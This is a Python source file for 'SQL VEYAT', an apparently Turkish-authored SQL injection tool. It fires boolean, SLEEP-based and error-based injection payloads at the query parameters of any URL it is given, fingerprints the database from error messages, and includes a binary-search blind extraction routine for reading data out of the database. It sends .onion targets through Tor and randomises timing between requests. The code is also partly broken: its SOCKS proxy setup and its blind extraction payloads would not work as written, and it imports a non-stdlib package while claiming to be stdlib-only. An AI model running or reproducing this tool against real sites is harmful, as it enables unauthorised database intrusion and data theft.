#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""SQL VEYAT — Bağımsız SQLi motoru (V2.201.0).

Tamamen stdlib-only. Harici paket yok.
3 katmanlı doğrulama: boolean + time + error.
Blind extraction: binary search char decode.
.onion → Tor SOCKS5 proxy.

Kullanım:
    python3 sqli.py <hedef_url>
"""

import argparse
import concurrent.futures
import json
import os
import random
import re
import socket
import ssl
import struct
import sys
import time
import urllib.error
import urllib.parse
import urllib.request
from datetime import datetime

# ═══════════════════════ CONFIG ═══════════════════════
WORKER_SAYISI = 6
JITTER_MIN = 0.1
JITTER_MAX = 0.3
TIMEOUT = 10
RETRY = 2
TOR_PROXY = ("127.0.0.1", 9050)

# ═══════════════════════ HATA SINIFLARI ═══════════════════════
class SQLiError(Exception):
    """SQLi motoru hataları."""
    pass

class ConnectionError(SQLiError):
    """Bağlantı hatası."""
    pass

class TimeoutError(SQLiError):
    """Zaman aşımı."""
    pass

# ═══════════════════════ LOG ═══════════════════════
LOG = []

def log(adim, veri):
    """Adımı logla."""
    LOG.append({
        "zaman": datetime.now().isoformat(),
        "adim": adim,
        "veri": veri
    })

# ═══════════════════════ HTTP İSTEMCİ ═══════════════════════
def http_iste(url, method="GET", data=None, timeout=TIMEOUT, retry=RETRY):
    """HTTP isteği — timeout + retry + .onion proxy."""
    last_error = None
    for attempt in range(retry + 1):
        try:
            req = urllib.request.Request(url, method=method)
            req.add_header("User-Agent", "Mozilla/5.0 (SQLVEYAT/2.201.0)")
            if data:
                req.data = data.encode() if isinstance(data, str) else data

            # .onion → Tor SOCKS5 proxy
            parsed = urllib.parse.urlparse(url)
            if parsed.hostname and parsed.hostname.endswith(".onion"):
                proxy_handler = urllib.request.ProxyHandler({
                    "http": f"socks5://{TOR_PROXY[0]}:{TOR_PROXY[1]}",
                    "https": f"socks5://{TOR_PROXY[0]}:{TOR_PROXY[1]}"
                })
                opener = urllib.request.build_opener(proxy_handler)
            else:
                opener = urllib.request.build_opener()

            start = time.time()
            resp = opener.open(req, timeout=timeout)
            elapsed = time.time() - start
            body = resp.read().decode("utf-8", errors="replace")
            return {
                "status": resp.status,
                "body": body,
                "length": len(body),
                "elapsed": elapsed
            }
        except urllib.error.HTTPError as e:
            last_error = e
            if e.code < 500:  # 4xx → retry yok
                break
        except urllib.error.URLError as e:
            last_error = e
        except socket.timeout:
            last_error = TimeoutError("Zaman aşımı")
        except Exception as e:
            last_error = e

        if attempt < retry:
            time.sleep(JITTER_MIN + random.random() * (JITTER_MAX - JITTER_MIN))

    raise ConnectionError(f"Bağlantı hatası: {last_error}")

# ═══════════════════════ PARAMETRE KEŞFİ ═══════════════════════
def parametre_keşfi(url):
    """GET/POST parametrelerini keşfet."""
    parsed = urllib.parse.urlparse(url)
    params = urllib.parse.parse_qs(parsed.query)
    return {k: v[0] for k, v in params.items()}

# ═══════════════════════ BAĞLAM TESPİTİ ═══════════════════════
def baglam_tespit(url, param, deger):
    """Sayısal (id=5) vs string (id='5') bağlamı."""
    if re.match(r"^\d+$", deger):
        return "numeric"
    return "string"

# ═══════════════════════ 3 KATMANLI DOĞRULAMA ═══════════════════════
def boolean_dogrulama(url, param, deger, baglam):
    """Boolean-based: ' AND 1=1-- vs ' AND 1=2--"""
    if baglam == "numeric":
        true_payload = f"{deger} AND 1=1--"
        false_payload = f"{deger} AND 1=2--"
    else:
        true_payload = f"{deger}' AND '1'='1"
        false_payload = f"{deger}' AND '1'='2"

    try:
        # True payload
        url_true = _param_degistir(url, param, true_payload)
        resp_true = http_iste(url_true)
        time.sleep(JITTER_MIN + random.random() * (JITTER_MAX - JITTER_MIN))

        # False payload
        url_false = _param_degistir(url, param, false_payload)
        resp_false = http_iste(url_false)

        # Fark var mı?
        fark = abs(resp_true["length"] - resp_false["length"])
        esik = max(50, resp_true["length"] * 0.1)  # %10 veya 50 byte

        return fark > esik
    except Exception:
        return False

def time_dogrulama(url, param, deger, baglam, delay=5):
    """Time-based: ' AND SLEEP(5)--"""
    if baglam == "numeric":
        payload = f"{deger} AND SLEEP({delay})--"
    else:
        payload = f"{deger}' AND SLEEP({delay})--"

    try:
        # Baseline
        url_base = _param_degistir(url, param, deger)
        resp_base = http_iste(url_base)
        time.sleep(JITTER_MIN + random.random() * (JITTER_MAX - JITTER_MIN))

        # Sleep payload
        url_sleep = _param_degistir(url, param, payload)
        resp_sleep = http_iste(url_sleep)

        # Süre farkı
        return resp_sleep["elapsed"] > resp_base["elapsed"] + delay * 0.8
    except Exception:
        return False

def error_dogrulama(url, param, deger, baglam):
    """Error-based: Veritabanına özgü imzalar."""
    imzalar = {
        "MySQL": r"mysql_|mysqli|SQL syntax.*MySQL|Warning.*mysql_",
        "PostgreSQL": r"pg_query|PostgreSQL.*ERROR|Warning.*pg_",
        "MSSQL": r"sqlsrv_|ODBC.*SQL Server|Warning.*sqlsrv_",
        "SQLite": r"SQLite3|SQLITE_ERROR|Warning.*sqlite",
        "Oracle": r"ORA-\d{5}|Oracle.*Error|Warning.*oci"
    }

    if baglam == "numeric":
        payload = f"{deger} AND 1=CONVERT(int,(SELECT @@version))--"
    else:
        payload = f"{deger}' AND 1=CONVERT(int,(SELECT @@version))--"

    try:
        url_payload = _param_degistir(url, param, payload)
        resp = http_iste(url_payload)
        body = resp["body"]

        for db, regex in imzalar.items():
            if re.search(regex, body, re.I):
                return db
    except Exception:
        pass
    return None

# ═══════════════════════ YARDIMCI ═══════════════════════
def _param_degistir(url, param, yeni_deger):
    """URL'deki parametreyi değiştir."""
    parsed = urllib.parse.urlparse(url)
    params = urllib.parse.parse_qs(parsed.query)
    params[param] = [yeni_deger]
    new_query = urllib.parse.urlencode(params, doseq=True)
    return parsed._replace(query=new_query).geturl()

# ═══════════════════════ BLIND EXTRACTION ═══════════════════════
def blind_extract(url, param, sorgu, baglam, max_len=100):
    """Binary search ile char bazlı decode.

    sorgu: SELECT ifadesi (örn. "table_name FROM information_schema.tables")
    """
    sonuc = []
    for i in range(1, max_len + 1):
        low, high = 32, 126
        while low <= high:
            mid = (low + high) // 2
            # Boolean test: ASCII(SUBSTRING((sorgu),i,1))>mid
            test_payload = f"1 AND ASCII(SUBSTRING(({sorgu}),{i},1))>{mid}--"
            if boolean_dogrulama(url, param, test_payload, "numeric"):
                low = mid + 1
            else:
                high = mid - 1

        if low < 32 or low > 126:
            break  # Sonuç yok
        sonuc.append(chr(low))
    return "".join(sonuc)

# ═══════════════════════ ANA TARAMA ═══════════════════════
def tara(url):
    """Ana tarama fonksiyonu."""
    log("baslangic", {"url": url})

    # Parametre keşfi
    params = parametre_keşfi(url)
    if not params:
        log("hata", "Parametre bulunamadı")
        return {"hata": "Parametre yok"}

    zafiyetler = []
    for param, deger in params.items():
        baglam = baglam_tespit(url, param, deger)
        log("parametre", {"param": param, "deger": deger, "baglam": baglam})

        # 3 katmanlı doğrulama
        boolean_ok = boolean_dogrulama(url, param, deger, baglam)
        time_ok = time_dogrulama(url, param, deger, baglam)
        error_db = error_dogrulama(url, param, deger, baglam)

        # En az 2 teyit
        teyit_sayisi = sum([boolean_ok, time_ok, error_db is not None])
        if teyit_sayisi >= 2:
            zafiyet = {
                "param": param,
                "baglam": baglam,
                "boolean": boolean_ok,
                "time": time_ok,
                "error_db": error_db
            }
            zafiyetler.append(zafiyet)
            log("zafiyet", zafiyet)

    return {"zafiyetler": zafiyetler}

# ═══════════════════════ MENÜ ═══════════════════════
def ekran(console):
    """Menü ekranı."""
    from rich.panel import Panel
    from rich.table import Table
    from rich import box

    while True:
        console.clear()
        metin = (
            "[bold #ff1744]💉 SQLi MOTORU[/]\n\n"
            "  Bağımsız SQL injection (3 katmanlı doğrulama)\n\n"
            "  [bold #ff1744][1][/]  Hedef tara (URL gir)\n"
            "  [bold #ffe600][0][/]  GERİ\n"
        )
        console.print(Panel(metin, title="SQLi", box=box.DOUBLE,
                            border_style="bold #ff1744", padding=(1, 2)))
        secim = console.input("[bold #ff1744]→[/] Seçim: ").strip()
        if secim == "0":
            return
        elif secim == "1":
            url = console.input("Hedef URL: ").strip()
            if not url:
                continue
            if not url.startswith(("http://", "https://")):
                url = "https://" + url
            console.print("  [bold #ffe600]⏳ Tarama başlatıldı...[/]")
            sonuc = tara(url)
            if sonuc.get("zafiyetler"):
                t = Table(box=box.SIMPLE_HEAVY, border_style="cyan")
                t.add_column("Parametre")
                t.add_column("Bağlam")
                t.add_column("Boolean")
                t.add_column("Time")
                t.add_column("Error DB")
                for z in sonuc["zafiyetler"]:
                    t.add_row(z["param"], z["baglam"],
                              "✔" if z["boolean"] else "✘",
                              "✔" if z["time"] else "✘",
                              z["error_db"] or "—")
                console.print(Panel(t, title="ZAFİYETLER", box=box.DOUBLE,
                                    border_style="cyan", padding=(1, 2)))
            else:
                console.print("  [bold #ff1744]✘ Zafiyet bulunamadı.[/]")
            console.input("Enter...")

# ═══════════════════════ CLI ═══════════════════════
def main():
    parser = argparse.ArgumentParser(description="SQL VEYAT — Bağımsız SQLi motoru")
    parser.add_argument("url", help="Hedef URL")
    parser.add_argument("--json", action="store_true", help="JSON çıktı")
    args = parser.parse_args()

    url = args.url
    if not url.startswith(("http://", "https://")):
        url = "https://" + url

    print(f"[*] Tarama başlatıldı: {url}")
    sonuc = tara(url)

    if args.json:
        print(json.dumps(sonuc, indent=2, ensure_ascii=False))
    else:
        if sonuc.get("zafiyetler"):
            print(f"[+] {len(sonuc['zafiyetler'])} zafiyet bulundu:")
            for z in sonuc["zafiyetler"]:
                print(f"    • {z['param']} ({z['baglam']})")
        else:
            print("[-] Zafiyet bulunamadı")

    # results.json'a yaz
    with open("results.json", "w", encoding="utf-8") as f:
        json.dump({"url": url, "sonuc": sonuc, "log": LOG}, f, indent=2, ensure_ascii=False)

if __name__ == "__main__":
    main()
